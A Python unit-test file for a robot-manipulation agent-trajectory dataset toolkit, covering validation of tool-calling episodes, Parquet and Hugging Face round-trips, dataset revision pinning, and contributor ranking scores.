                    "description": "Crop and zoom into a camera view.",
                    "parameters": {
                        "type": "object",
                        "properties": {"camera_id": {"type": "string"}, "box_2d": {"type": "array"}},
                        "required": ["camera_id", "box_2d"],
                    },
                },
            },
            {
                "type": "function",
                "function": {
                    "name": "python",
                    "description": "Execute stateful Python code in robot sandbox.",
                    "parameters": {
                        "type": "object",
                        "properties": {"input": {"type": "string"}},
                        "required": ["input"],
                    },
                },
            },
        ]

        ep_w0 = {
            "uid": "cap_ep0001_w0",
            "tools": tools,
            "messages": [
                {"role": "system", "content": "Control the Franka arm via `image_zoom_in` and stateful `python`."},
                {
                    "role": "user",
                    "content": [
                        {"type": "image", "image": "frames/ep0001/t00_agentview.png"},
                        {"type": "image", "image": "frames/ep0001/t00_wrist.png"},
                        {"type": "text", "text": "Task: pick up the cup and place it on the coaster."},
                    ],
                },
                {
                    "role": "assistant",
                    "reasoning_content": "Zoom into the cup rim first using the wrist camera.",
                    "content": "",
                    "tool_calls": [
                        {
                            "id": "call_zoom_01",
                            "type": "function",
                            "function": {
                                "name": "image_zoom_in",
                                "arguments": json.dumps({"camera_id": "wrist", "box_2d": [100, 120, 320, 340]}),
                            },
                        }
                    ],
                },
                {
                    "role": "tool",
                    "tool_call_id": "call_zoom_01",
                    "name": "image_zoom_in",
                    "content": [
                        # Single cropped image inside role='tool' must NOT trigger declared_cameras mismatch warning
                        {"type": "image", "image": "frames/ep0001/t01_wrist.png"},
                        {"type": "text", "text": json.dumps({"status": "ok", "camera_id": "wrist"})},
                    ],
                },
                {
                    "role": "assistant",
                    "reasoning_content": "Descend straight to z=-0.05 m.",
                    "content": "",
                    "tool_calls": [
                        {
                            "id": "call_py_bad",
                            "type": "function",
                            "function": {
                                "name": "python",
                                "arguments": json.dumps({"input": "move_ee(pos=[0.3, 0.1, -0.05])"}),
                            },
                        }
                    ],
                },
                {
                    "role": "tool",
                    "tool_call_id": "call_py_bad",
                    "name": "python",
                    "content": "ValueError: z=-0.05 violates table safety floor (min z=0.02).",
                },
                {
                    "role": "assistant",
                    "reasoning_content": "Safety guard rejected z=-0.05; move to safe height z=0.08 instead.",
                    "content": "",
                    "tool_calls": [
                        {
                            "id": "call_py_fix",
                            "type": "function",
                            "function": {
                                "name": "python",
                                "arguments": json.dumps({"input": "move_ee(pos=[0.3, 0.1, 0.08])\ncapture()"}),
                            },
                        }
                    ],
                },
                {
                    "role": "tool",
                    "tool_call_id": "call_py_fix",
                    "name": "python",
                    "content": [
                        {"type": "image", "image": "frames/ep0001/t02_agentview.png"},
                        {"type": "image", "image": "frames/ep0001/t02_wrist.png"},
                        {"type": "text", "text": json.dumps({"status": "ok", "eef_pos_m": [0.3, 0.1, 0.08]})},
                    ],
                },
            ],
            # Mask out guard-rejected turn msg[4], supervise active perception msg[2] and recovery msg[6]
            "supervise": [2, 6],
            "meta": {
                "episode_id": "cap_ep0001",
                "window_index": 0,
                "benchmark": "libero",
                "suite_or_task": "cup_place/task_1",
                "layout_id": "layout_01",
                "split": "train",
                "success": True,
                "turn_annotations": [
                    {"msg_idx": 2, "kind": "active_perception"},
                    {"msg_idx": 4, "kind": "guard_rejected_retry"},
                    {"msg_idx": 6, "kind": "error_recovery"},
                ],
            },
        }

        # Second compacted window of the SAME physical episode (cap_ep0001)
        ep_w1 = {
            "uid": "cap_ep0001_w1",
            "tools": tools,
            "messages": [
                {"role": "system", "content": "Control the Franka arm via `image_zoom_in` and stateful `python`."},
                {
                    "role": "user",
                    "content": [
                        {"type": "image", "image": "frames/ep0001/t02_agentview.png"},
                        {"type": "image", "image": "frames/ep0001/t02_wrist.png"},
                        {"type": "text", "text": "Compacted context summary: cup is grasped above coaster."},
                    ],
                },
                {
                    "role": "assistant",
                    "reasoning_content": "Repeated prior call from window 0 carried only as history.",
                    "content": "",
                    "tool_calls": [
                        {
                            "id": "call_py_fix",
                            "type": "function",
                            "function": {
                                "name": "python",
                                "arguments": json.dumps({"input": "move_ee(pos=[0.3, 0.1, 0.08])\ncapture()"}),
                            },
                        }
                    ],
                },
                {
                    "role": "tool",
                    "tool_call_id": "call_py_fix",
                    "name": "python",
                    "content": json.dumps({"status": "ok", "eef_pos_m": [0.3, 0.1, 0.08]}),
                },
                {
                    "role": "assistant",
                    "reasoning_content": "Open gripper to release cup on coaster.",
                    "content": "",
                    "tool_calls": [
                        {
                            "id": "call_py_release",
                            "type": "function",
                            "function": {
                                "name": "python",
                                "arguments": json.dumps({"input": "gripper('open')"}),
                            },
                        }
                    ],
                },
                {
                    "role": "tool",
                    "tool_call_id": "call_py_release",
                    "name": "python",
                    "content": json.dumps({"status": "ok", "gripper": "open"}),
                },
            ],
            "supervise": [2, 4] if duplicate_window_sup else [4],
            "meta": {
                "episode_id": "cap_ep0001",
                "window_index": 1,
                "compacted_from_uid": "cap_ep0001_w0",
                "benchmark": "libero",
                "suite_or_task": "cup_place/task_1",
                "layout_id": "layout_01",
                "split": "train",
                "success": True,
            },
        }

        _write_jsonl([ep_w0, ep_w1], dst / "rollouts.jsonl")
        return dst

    def test_superset_tool_calling_and_code_sandbox_validation(self) -> None:
        from datakit.scripts.build_review import build_review_html
        from portal.scripts.audit_pr import inspect_review_html

        with tempfile.TemporaryDirectory(prefix="sharerua_test_superset_") as td:
            root = Path(td)
            ds = self._build_tool_calling_dataset(root, duplicate_window_sup=False)
            rep = validate_dataset(ds, write_report=True)
            self.assertEqual(rep["status"], "PASS", rep["errors"])
            self.assertTrue(rep["checks"]["chat_roles_and_boundaries"])
            self.assertTrue(rep["checks"]["tool_call_pairing_ok"])
            self.assertTrue(rep["checks"]["all_referenced_images_decoded"])
            self.assertTrue(rep["checks"]["causal_user_anti_leakage"])
            # 2 compacted window rows share 1 physical episode_id -> deduplicated for layout cap
            self.assertEqual(rep["stats"]["episodes"], 2)
            self.assertEqual(rep["stats"]["unique_physical_episodes"], 1)
            self.assertEqual(rep["stats"]["max_episodes_per_layout"], 1)
            self.assertEqual(rep["stats"]["episodes_with_tools"], 2)
            self.assertEqual(rep["stats"]["tool_call_turns"], 5)
            self.assertEqual(rep["stats"]["total_tool_calls"], 5)
            self.assertEqual(rep["stats"]["tool_response_messages"], 5)
            self.assertEqual(rep["stats"]["tool_returned_images"], 3)
            self.assertEqual(rep["stats"]["supervised_turns"], 3)
            self.assertEqual(rep["stats"]["masked_assistant_turns"], 2)
            # Single cropped image inside role='tool' must NOT produce a camera-count warning
            self.assertFalse(any("while contract.json declares" in w for w in rep["warnings"]))

            # Build interactive HTML review and verify audit_pr parser accepts it cleanly
            html_path = build_review_html(ds, max_episodes=2)
            html_text = html_path.read_text(encoding="utf-8")
            errs: list[str] = []
            warns: list[str] = []
            summary = inspect_review_html(html_text, ["agentview", "wrist"], errs, warns)
            self.assertEqual(errs, [])
            self.assertEqual(summary["embedded_episodes"], 2)
            self.assertIn("image_zoom_in", html_text)
            self.assertIn("guard_rejected_retry", html_text)
            self.assertIn("sanitized_native", html_text)

            # Negative 1: duplicate supervision of same tool_call_id across windows of same episode_id -> FAIL
            ds_dup = self._build_tool_calling_dataset(root / "dup", duplicate_window_sup=True)
            rep_dup = validate_dataset(ds_dup, write_report=False)
            self.assertEqual(rep_dup["status"], "FAIL")
            self.assertTrue(any("duplicate supervision" in e for e in rep_dup["errors"]))

            # Negative 2: unmatched tool_call_id -> FAIL
            rows = [json.loads(ln) for ln in (ds / "rollouts.jsonl").read_text(encoding="utf-8").splitlines() if ln.strip()]
            bad_ep = json.loads(json.dumps(rows[0]))
            bad_ep["messages"][3]["tool_call_id"] = "nonexistent_call_999"
            bad_dir = root / "bad_call_id"
            shutil.copytree(ds, bad_dir)
            _write_jsonl([bad_ep], bad_dir / "rollouts.jsonl")
            rep_bad = validate_dataset(bad_dir, write_report=False)
            self.assertEqual(rep_bad["status"], "FAIL")
            self.assertFalse(rep_bad["checks"]["tool_call_pairing_ok"])

            # Negative 3: image block inside assistant -> FAIL
            bad_img_ep = json.loads(json.dumps(rows[0]))
            bad_img_ep["messages"][2]["content"] = [{"type": "image", "image": "frames/ep0001/t00_wrist.png"}]
            bad_img_dir = root / "bad_asst_img"
            shutil.copytree(ds, bad_img_dir)
            _write_jsonl([bad_img_ep], bad_img_dir / "rollouts.jsonl")
            rep_bad_img = validate_dataset(bad_img_dir, write_report=False)
            self.assertEqual(rep_bad_img["status"], "FAIL")
            self.assertTrue(any("only permitted in 'user' or 'tool'" in e for e in rep_bad_img["errors"]))

    def test_superset_parquet_v2_roundtrip_and_hf_datasets(self) -> None:
        from datakit.scripts.parquet_io import pyarrow_available, unpack_parquet_to_staging

        if not pyarrow_available():
            self.skipTest("pyarrow not installed")

        with tempfile.TemporaryDirectory(prefix="sharerua_test_pq_v2_") as td:
            root = Path(td)
            fake_repo = root / "repo"
            (fake_repo / "contributions").mkdir(parents=True)
            shutil.copytree(REPO_ROOT / "portal" / "registry", fake_repo / "portal" / "registry")

            ws = root / "ws_tool"
            staging = ws / "staging"
            built = self._build_tool_calling_dataset(root / "src")
            shutil.copytree(built, staging)

            contrib_dir = pack_submission(
                ws,
                fake_repo,
                rebuild_site=False,
                output_format="parquet",
            )
            self.assertTrue((contrib_dir / "validation_report.json").exists())
            hf_dir = ws / "hf_dataset"
            rep_pq = validate_dataset(hf_dir, write_report=False)
            self.assertEqual(rep_pq["status"], "PASS", rep_pq["errors"])
            self.assertEqual(rep_pq["storage_format"], "parquet")
            self.assertEqual(rep_pq["stats"]["episodes_with_tools"], 2)
            self.assertEqual(rep_pq["stats"]["tool_call_turns"], 5)
            self.assertEqual(rep_pq["stats"]["tool_response_messages"], 5)
            self.assertEqual(rep_pq["stats"]["tool_returned_images"], 3)
            self.assertEqual(rep_pq["stats"]["masked_assistant_turns"], 2)

            # Lossless round-trip via unpack_parquet_to_staging
            unpacked = root / "unpacked"
            unpack_stats = unpack_parquet_to_staging(hf_dir, unpacked)
            self.assertEqual(unpack_stats["episodes"], 2)
            rep_unpacked = validate_dataset(unpacked, write_report=False)
            self.assertEqual(rep_unpacked["status"], "PASS", rep_unpacked["errors"])

            unpacked_rows = [
                json.loads(ln)
                for ln in (unpacked / "rollouts.jsonl").read_text(encoding="utf-8").splitlines()
                if ln.strip()
            ]
            ep0 = unpacked_rows[0]
            self.assertEqual(len(ep0["tools"]), 2)
            self.assertEqual(ep0["messages"][2]["reasoning_content"], "Zoom into the cup rim first using the wrist camera.")
            self.assertEqual(ep0["messages"][2]["tool_calls"][0]["id"], "call_zoom_01")
            self.assertEqual(ep0["messages"][3]["role"], "tool")
            self.assertEqual(ep0["messages"][3]["tool_call_id"], "call_zoom_01")
            self.assertEqual(ep0["messages"][3]["name"], "image_zoom_in")
            self.assertEqual(ep0["messages"][3]["content"][0]["type"], "image")
            self.assertEqual(ep0["supervise"], [2, 6])

            # Verify Hugging Face datasets.load_dataset reads v2 Parquet natively if installed
            try:
                from datasets import load_dataset

                ds_hf = load_dataset("parquet", data_files=str(hf_dir / "data" / "train-*.parquet"), split="train")
                self.assertEqual(len(ds_hf), 2)
                row0 = ds_hf[0]
                self.assertIsNotNone(row0["tools_json"])
                self.assertEqual(len(json.loads(row0["tools_json"])), 2)
                self.assertEqual(row0["messages"][2]["reasoning_content"], "Zoom into the cup rim first using the wrist camera.")
                self.assertEqual(row0["messages"][3]["role"], "tool")
                self.assertEqual(row0["messages"][3]["tool_call_id"], "call_zoom_01")
                self.assertGreater(len(row0["images"]), 0)
                self.assertTrue(hasattr(row0["preview_image"], "size"))
            except ImportError:
                pass

    def test_converted_data_eef_observation_state_guidance(self) -> None:
        with tempfile.TemporaryDirectory(prefix="sharerua_test_eef_state_") as td:
            root = Path(td)
            # 1. Converted demo WITH EEF state -> PASS, contract_has_eef_state=True, zero state warnings
            ds_ok = self._clone_example(
                root,
                "eef_ok",
                {
                    "is_example": False,
                    "source_track": "offline_demo_converted",
                    "hf_dataset_id": "demo-org/eef-ok",
                    "contributors": [{"name": "Alice Test"}],
                },
            )
            rep_ok = validate_dataset(ds_ok, write_report=False)
            self.assertEqual(rep_ok["status"], "PASS", rep_ok["errors"])
            self.assertTrue(rep_ok["stats"]["contract_has_eef_state"])
            self.assertGreater(rep_ok["stats"]["observation_turns_with_state"], 0)
            self.assertFalse(any("EEF" in w or "serialized state" in w for w in rep_ok["warnings"]))

            # 2. Converted demo with joint-only state_spec -> PASS with soft EEF preference warning
            ds_joint = self._clone_example(
                root,
                "joint_only",
                {
                    "is_example": False,
                    "source_track": "offline_demo_converted",
                    "hf_dataset_id": "demo-org/joint-only",
                    "contributors": [{"name": "Alice Test"}],
                },
            )
            con = json.loads((ds_joint / "contract.json").read_text(encoding="utf-8"))
            con["state_spec"]["fields"] = [
                {"name": "joint_q_rad", "shape": [7], "unit": "rad", "description": "Arm joint angles"}
            ]
            (ds_joint / "contract.json").write_text(json.dumps(con, indent=2), encoding="utf-8")
            rep_joint = validate_dataset(ds_joint, write_report=False)
            self.assertEqual(rep_joint["status"], "PASS", rep_joint["errors"])
            self.assertFalse(rep_joint["stats"]["contract_has_eef_state"])
            self.assertTrue(any("non-EEF fields only" in w for w in rep_joint["warnings"]))

            # 3. Converted demo missing state JSON in user turns -> PASS with soft missing-state warning
            def _strip_state(_i: int, row: dict) -> dict:
                for msg in row["messages"]:
                    if msg.get("role") == "user" and isinstance(msg.get("content"), list):
                        for blk in msg["content"]:
                            if blk.get("type") == "text":
                                blk["text"] = "Step observation (images only)"
                return row

            ds_nostate = self._clone_example(
                root,
                "no_state",
                {
                    "is_example": False,
                    "source_track": "offline_demo_converted",
                    "hf_dataset_id": "demo-org/no-state",
                    "contributors": [{"name": "Alice Test"}],
                },
                row_fn=_strip_state,
            )
            rep_nostate = validate_dataset(ds_nostate, write_report=False)
            self.assertEqual(rep_nostate["status"], "PASS", rep_nostate["errors"])
            self.assertEqual(rep_nostate["stats"]["observation_turns_with_state"], 0)
            self.assertTrue(any("0 observation turns with serialized state" in w for w in rep_nostate["warnings"]))

    def test_hf_revision_pinning_upstream_drift_and_patrol_classification(self) -> None:
        from unittest.mock import patch
        from datakit.scripts.validate import hf_preview_download_url, validate_submission
        from portal.scripts.audit_pr import verify_hf_remote
        from portal.scripts.hf_health_patrol import classify_patrol_entry

        pinned_sha = "a" * 40
        newer_sha = "b" * 40

        # 1. Submission validation accepts optional 40-char hf_revision or 'main', rejects bad values
        base_sub = {
            "schema_version": "sharerua.submission.v1",
            "slug": "rev_test_demo",
            "title": "Revision Test Demo",
            "benchmark_id": "libero",
            "source_track": "native_agentic",
            "cot_source": "native",
            "contributors": [{"name": "Alice Test"}],
            "hf_dataset_id": "demo-org/rev-test",
            "hf_revision": pinned_sha,
            "license": "Apache-2.0",
            "holdout_verified": True,
            "dataset_split": "train",
            "dataset_meta": {"data_origin": "evaluation_rollout"},
        }
        errs, warns = [], []
        validate_submission(base_sub, errs, warns)
        self.assertEqual(errs, [])
        self.assertEqual(
            hf_preview_download_url("demo-org/rev-test", pinned_sha),
            f"https://huggingface.co/datasets/demo-org/rev-test/resolve/{pinned_sha}/rev-test.html?download=true",
        )
        self.assertEqual(
            hf_preview_download_url("demo-org/rev-test"),
            "https://huggingface.co/datasets/demo-org/rev-test/resolve/main/rev-test.html?download=true",
        )

        bad_sub = dict(base_sub, hf_revision="not-a-sha")
        bad_errs, bad_warns = [], []
        validate_submission(bad_sub, bad_errs, bad_warns)
        self.assertTrue(any("hf_revision" in e for e in bad_errs))

        # 2. verify_hf_remote checks pinned tree/<sha> and flags newer main as non-blocking upstream_updated
        seen_urls: list[str] = []

        class _FakeResp:
            def __init__(self, payload: object) -> None:
                self._raw = json.dumps(payload).encode("utf-8")
                self.headers = {}

            def read(self) -> bytes:
                return self._raw

            def __enter__(self):
                return self

            def __exit__(self, *_a):
                return False

        def _fake_urlopen(req, timeout=15):
            url = req.full_url if hasattr(req, "full_url") else str(req)
            seen_urls.append(url)
            if url.endswith("/api/datasets/demo-org/rev-test"):
                return _FakeResp({"private": False, "sha": newer_sha})
            if f"/tree/{pinned_sha}/data?recursive=true" in url:
                return _FakeResp([{"path": "data/train-00000.parquet", "lfs": {"oid": "c" * 64, "size": 123}}])
            if url.endswith(f"/tree/{pinned_sha}"):
                return _FakeResp([{"path": "data"}, {"path": "rev-test.html"}, {"path": "contract.json"}])
            raise AssertionError(f"Unexpected URL fetched: {url}")

        v_errs, v_warns = [], []
        with patch("urllib.request.urlopen", side_effect=_fake_urlopen):
            hf_res = verify_hf_remote(
                "demo-org/rev-test",
                None,
                v_errs,
                v_warns,
                expected_parquet_shards=[{"path": "data/train-00000.parquet", "sha256": "c" * 64}],
                storage_format="parquet",
                hf_revision=pinned_sha,
            )
        self.assertEqual(v_errs, [])
        self.assertTrue(hf_res["pinned_revision"])
        self.assertTrue(hf_res["upstream_updated"])
        self.assertEqual(hf_res["remote_main_sha"], newer_sha)
        self.assertTrue(hf_res["parquet_sha256_match"])
        self.assertTrue(any(f"/tree/{pinned_sha}" in u for u in seen_urls))
        self.assertTrue(any("newer commits than pinned hf_revision" in w for w in v_warns))

        # 3. Patrol state classification covers all five health states
        self.assertEqual(classify_patrol_entry({"errors": [], "hf_remote_verification": {"upstream_updated": False}}), "SYNCED")
        self.assertEqual(classify_patrol_entry({"errors": [], "hf_remote_verification": {"upstream_updated": True}}), "UPSTREAM_UPDATED")
        self.assertEqual(
            classify_patrol_entry({
                "errors": ["HF Parquet shard 'data/a.parquet' LFS SHA256 (111...) does not match validation_report.json (222...)"],
                "hf_remote_verification": {"checked": True, "reachable": True},
            }),
            "DRIFTED",
        )
        self.assertEqual(
            classify_patrol_entry({
                "errors": ["HF dataset 'x/y' HTTP 404: ensure it is uploaded and public"],
                "hf_remote_verification": {"checked": True, "reachable": False},
            }),
            "UNREACHABLE",
        )
        self.assertEqual(
            classify_patrol_entry({
                "errors": ["submission.json: 'holdout_verified' must be true"],
                "hf_remote_verification": {"checked": True, "reachable": True},
            }),
            "LOCAL_ERROR",
        )

    def test_ranking_v2_anti_split_fairness_and_pioneer_cap_on_expansion(self) -> None:
        from portal.scripts.build_site import build_site_catalog

        with tempfile.TemporaryDirectory(prefix="sharerua_test_rank_v2_") as td:
            fake_repo = Path(td) / "repo"
            (fake_repo / "contributions").mkdir(parents=True)
            (fake_repo / "portal" / "site").mkdir(parents=True)
            shutil.copytree(REPO_ROOT / "portal" / "registry", fake_repo / "portal" / "registry")
            base_contract = json.loads((EXAMPLE_DIR / "contract.json").read_text(encoding="utf-8"))

            def _add(slug: str, *, bid: str, submitted_at: str, eps: int, gh: str, name: str, aff: str, init_eps: int | None = None) -> None:
                cdir = fake_repo / "contributions" / slug
                cdir.mkdir(parents=True)
                sub = {
                    "schema_version": "sharerua.submission.v1",
                    "slug": slug,
                    "title": slug,
                    "benchmark_id": bid,
                    "contribution_type": "new_dataset",
                    "source_track": "native_agentic",
                    "cot_source": "native",
                    "dataset_split": "train",
                    "training_eligible": True,
                    "is_example": False,
                    "hf_dataset_id": f"demo/{slug}",
                    "license": "MIT",
                    "holdout_verified": True,
                    "submitted_at": submitted_at,
                    "contributors": [{"name": name, "github": gh, "affiliation": aff}],
                    "dataset_meta": {"data_origin": "evaluation_rollout", "rollout_method": "m1", "cot_pattern": "stepwise_visual_cot"},
                }
                if init_eps is not None:
                    sub["initial_episodes"] = init_eps
                    sub["updated_at"] = "2026-12-21"
                rep = {
                    "status": "PASS",
                    "storage_format": "parquet",
                    "validation_scope": "full",
                    "stats": {
                        "episodes": eps,
                        "supervised_turns": eps * 10,
                        "image_references": eps * 20,
                        "unique_tasks": 10,
                        "unique_layouts": eps // 2,
                    },
                }
                (cdir / "submission.json").write_text(json.dumps(sub, indent=2), encoding="utf-8")
                (cdir / "validation_report.json").write_text(json.dumps(rep, indent=2), encoding="utf-8")
                (cdir / "contract.json").write_text(json.dumps(base_contract, indent=2), encoding="utf-8")

            # 1. Anti-split fairness: one 1,000-ep slug on metaworld vs five 200-ep slugs on calvin
            # Both get 1,000 pioneer eps and identical turns/layouts ratios -> exact same contribution_score!
            _add("single_1000", bid="metaworld", submitted_at="2026-12-01", eps=1000, gh="single_u", name="Single", aff="Single Lab")
            for i in range(5):
                _add(f"split_{i}", bid="calvin", submitted_at=f"2026-12-0{i+1}", eps=200, gh="split_u", name="Splitter", aff="Split Lab")

            # 2. Cross-benchmark diversity still scores strictly higher (500 on libero + 500 on simplerenv)
            _add("multi_a", bid="libero", submitted_at="2026-12-01", eps=500, gh="multi_u", name="Multi", aff="Multi Lab")
            _add("multi_b", bid="simplerenv", submitted_at="2026-12-01", eps=500, gh="multi_u", name="Multi", aff="Multi Lab")

            # 3. In-place expansion with initial_episodes=200 must NOT steal later contributor's 800 pioneer eps
            _add("exp_a", bid="robodojo", submitted_at="2026-12-01", eps=1200, gh="exp_a", name="Exp A", aff="Exp Lab A", init_eps=200)
            _add("exp_b", bid="robodojo", submitted_at="2026-12-02", eps=800, gh="exp_b", name="Exp B", aff="Exp Lab B")

            cat = build_site_catalog(fake_repo)
            self.assertEqual(cat["ranking_policy"]["schema_version"], "sharerua.ranking.v3")
            by_gh = {c["github"]: c for c in cat["contributors"]}
            ds_by_slug = {d["slug"]: d for d in cat["datasets"]}

            self.assertEqual(by_gh["single_u"]["contribution_score"], by_gh["split_u"]["contribution_score"])
            self.assertGreater(by_gh["multi_u"]["contribution_score"], by_gh["single_u"]["contribution_score"])
            self.assertEqual(ds_by_slug["exp_a"]["pioneer_episodes"], 200)
            self.assertEqual(ds_by_slug["exp_b"]["pioneer_episodes"], 800)
            self.assertEqual(ds_by_slug["exp_b"]["pioneer_multiplier"], 1.5)

            # 4. Ranking v3 invariants: honest layouts (0 never beats annotated), multi-turn depth (capped at 120),
            #    and same-benchmark merge across real_complete + real_partial splits
            from portal.scripts.build_site import compute_aggregated_member_score, compute_dataset_score

            base_sim = {
                "benchmark_id": "custom_test",
                "source_suite": "Custom",
                "environment_domain": "simulation",
                "contribution_type": "new_dataset",
                "data_origin": "evaluation_rollout",
                "source_track": "native_agentic",
                "cot_source": "native",
                "storage_format": "parquet",
                "validation_scope": "full",
                "episodes": 1000,
                "supervised_turns": 20000,
                "unique_layouts": 0,
            }
            s_nolay = compute_dataset_score(base_sim, pioneer_eps=1000)["score"]
            s_withlay = compute_dataset_score({**base_sim, "unique_layouts": 80}, pioneer_eps=1000)["score"]
            self.assertGreater(s_withlay, s_nolay)

            s_long = compute_dataset_score({**base_sim, "supervised_turns": 115000, "unique_layouts": 80}, pioneer_eps=1000)["score"]
            s_cap120 = compute_dataset_score({**base_sim, "supervised_turns": 120000, "unique_layouts": 80}, pioneer_eps=1000)["score"]
            s_overcap = compute_dataset_score({**base_sim, "supervised_turns": 500000, "unique_layouts": 80}, pioneer_eps=1000)["score"]
            self.assertGreater(s_long, s_withlay * 1.5)
            self.assertEqual(s_cap120, s_overcap)

            real_comp = {
                **base_sim,
                "benchmark_id": "real_piper",
                "environment_domain": "real_world",
                "outcome_tier": "success_complete",
                "episodes": 500,
                "supervised_turns": 25000,
                "unique_layouts": 50,
                "pioneer_episodes": 500,
            }
            real_part = {
                **real_comp,
                "outcome_tier": "goal_directed_partial",
                "pioneer_episodes": 500,
            }
            real_comp["ranking_score"] = compute_dataset_score(real_comp, pioneer_eps=500)["score"]
            real_part["ranking_score"] = compute_dataset_score(real_part, pioneer_eps=500)["score"]
            merged_score = compute_aggregated_member_score([(real_comp, 1), (real_part, 1)])
            self.assertLess(merged_score, real_comp["ranking_score"] + real_part["ranking_score"])

    def test_environment_domain_action_kind_leakage_and_preview_warnings(self) -> None:
        from datakit.scripts.validate import classify_action_space_kind, resolve_environment_domain
        from portal.scripts.audit_pr import inspect_review_html
        from portal.scripts.build_site import build_site_catalog

        # 1. Real-robot detection decoupled from benchmark_id prefix
        self.assertEqual(
            resolve_environment_domain({"benchmark_id": "custom_franka_gello", "environment_domain": "real_world"}),
            "real_world",
        )
        self.assertEqual(
            resolve_environment_domain(
                {"benchmark_id": "custom_franka_gello", "dataset_meta": {"environment": "Real Franka tabletop"}}
            ),
            "real_world",
        )
        self.assertEqual(
            resolve_environment_domain(
                {"benchmark_id": "custom_openeta", "dataset_meta": {"environment": "Simulation"}}
            ),
            "simulation",
        )

        # 2. Action space classification removes misleading 1 DoF for symbolic/tool/discrete actions
        self.assertEqual(
            classify_action_space_kind({"action_spec": {"control_mode": "agent_tool_calls", "fields": [{"name": "call", "shape": [1]}]}}),
            "tool_code",
        )
        self.assertEqual(
            classify_action_space_kind({"action_spec": {"control_mode": "discrete_action_plan", "fields": [{"name": "id", "shape": [1]}]}}),
            "discrete",
        )
        self.assertEqual(
            classify_action_space_kind({"action_spec": {"control_mode": "ee_delta_pose", "fields": [{"name": "dx", "shape": [7]}]}}),
            "continuous",
        )

        # 3. End-to-end build_site_catalog: custom real dataset credited as RealWorld + tool_code action_dim=0
        with tempfile.TemporaryDirectory(prefix="sharerua_test_domain_") as td:
            fake_repo = Path(td) / "repo"
            (fake_repo / "contributions" / "custom_real_demo").mkdir(parents=True)
            (fake_repo / "portal" / "site").mkdir(parents=True)
            shutil.copytree(REPO_ROOT / "portal" / "registry", fake_repo / "portal" / "registry")

            sub = {
                "schema_version": "sharerua.submission.v1",
                "slug": "custom_real_demo",
                "title": "Custom Real Demo",
                "summary": "Real Franka GELLO demo",
                "benchmark_id": "custom_franka_gello",
                "environment_domain": "real_world",
                "contribution_type": "new_dataset",
                "source_track": "native_agentic",
                "cot_source": "native",
                "dataset_split": "train",
                "training_eligible": True,
                "is_example": False,
                "hf_dataset_id": "demo/custom-real-demo",
                "license": "MIT",
                "submitted_at": "2026-12-20",
                "contributors": [{"name": "Alice", "github": "alice_r", "affiliation": "Real Lab"}],
                "dataset_meta": {"data_origin": "teleop_demo", "environment": "Real Franka tabletop", "outcome_tier": "success_complete"},
            }
            con = {
                "schema_version": "sharerua.contract.v1",
                "embodiment": "franka_gello_per_arm",
                "cameras": [{"id": "front", "role": "third_person"}],
                "state_spec": {"coordinate_frame": "base", "fields": [{"name": "eef_xyz", "shape": [3], "unit": "m"}]},
                "action_spec": {"coordinate_frame": "base", "control_mode": "agent_tool_calls", "fields": [{"name": "tool", "shape": [1], "unit": "tool_call"}]},
            }
            rep = {
                "status": "PASS",
                "storage_format": "parquet",
                "stats": {"episodes": 140, "supervised_turns": 1400, "image_references": 2800, "unique_tasks": 28, "unique_layouts": 140},
            }
            cdir = fake_repo / "contributions" / "custom_real_demo"
            (cdir / "submission.json").write_text(json.dumps(sub), encoding="utf-8")
            (cdir / "contract.json").write_text(json.dumps(con), encoding="utf-8")
            (cdir / "validation_report.json").write_text(json.dumps(rep), encoding="utf-8")

            cat = build_site_catalog(fake_repo)
            ds = cat["datasets"][0]
            self.assertEqual(ds["source_suite"], "RealWorld")
            self.assertEqual(ds["environment_domain"], "real_world")
            self.assertEqual(ds["action_kind"], "tool_code")
            self.assertEqual(ds["action_dim"], 0)
            self.assertEqual(cat["contributors"][0]["real_robot_episodes"], 140)
            self.assertTrue(any(b["id"] == "real_piper" for b in cat["benchmarks"]))
            self.assertTrue(any(b["id"] == "embodiedbench" for b in cat["benchmarks"]))
            self.assertTrue(any(b["id"] == "guava" for b in cat["benchmarks"]))

            # 3b. Custom + Adapter declared_total_episodes propagates cleanly to card & boards
            ca_dir = fake_repo / "contributions" / "ca_large"
            ca_dir.mkdir(parents=True)
            ca_sub = dict(sub, slug="ca_large", benchmark_id="custom_openeta", environment_domain="simulation",
                          contributors=[{"name": "OpenETA", "github": "openeta_u", "affiliation": "OpenETA Org"}],
                          dataset_meta={"data_origin": "other", "declared_total_episodes": 20700})
            ca_rep = {
                "status": "PASS",
                "storage_format": "custom_adapter",
                "validation_scope": "sample_verified",
                "stats": {"episodes": 4, "supervised_turns": 142, "image_references": 200, "unique_tasks": 4, "unique_layouts": 4},
            }
            (ca_dir / "submission.json").write_text(json.dumps(ca_sub), encoding="utf-8")
            (ca_dir / "contract.json").write_text(json.dumps(con), encoding="utf-8")
            (ca_dir / "validation_report.json").write_text(json.dumps(ca_rep), encoding="utf-8")
            (ca_dir / "converter.py").write_text("# adapter\n", encoding="utf-8")
            cat2 = build_site_catalog(fake_repo)
            ca_entry = next(d for d in cat2["datasets"] if d["slug"] == "ca_large")
            self.assertEqual(ca_entry["declared_total_episodes"], 20700)
            self.assertEqual(cat2["summary"]["declared_external_episodes"], 20700)
            ca_contrib = next(c for c in cat2["contributors"] if c["github"] == "openeta_u")
            self.assertEqual(ca_contrib["episodes"], 4)
            self.assertEqual(ca_contrib["declared_total_episodes"], 20700)
            self.assertEqual(ca_contrib["sample_verified_datasets"], 1)
            self.assertEqual(ca_contrib["full_verified_datasets"], 0)
            ca_org = next(o for o in cat2["organizations"] if o["affiliation"] == "OpenETA Org")
            self.assertEqual(ca_org["declared_total_episodes"], 20700)
            self.assertEqual(ca_org["sample_verified_datasets"], 1)
            self.assertEqual(ca_org["full_verified_datasets"], 0)

            # 3c. Multi-config non-data/ Parquet shards supported by find_parquet_shards & verify_hf_remote
            from unittest import mock
            from datakit.scripts.parquet_io import find_parquet_shards
            from portal.scripts.audit_pr import verify_hf_remote

            mc_dir = Path(td) / "mc_repo"
            (mc_dir / "LIBERO-Long" / "ETA0").mkdir(parents=True)
            (mc_dir / "RoboCasa" / "Kimi").mkdir(parents=True)
            (mc_dir / "LIBERO-Long" / "ETA0" / "eval-00000.parquet").write_bytes(b"p1")
            (mc_dir / "RoboCasa" / "Kimi" / "eval-00000.parquet").write_bytes(b"p2")
            found_mc = [p.relative_to(mc_dir).as_posix() for p in find_parquet_shards(mc_dir)]
            self.assertEqual(found_mc, ["LIBERO-Long/ETA0/eval-00000.parquet", "RoboCasa/Kimi/eval-00000.parquet"])

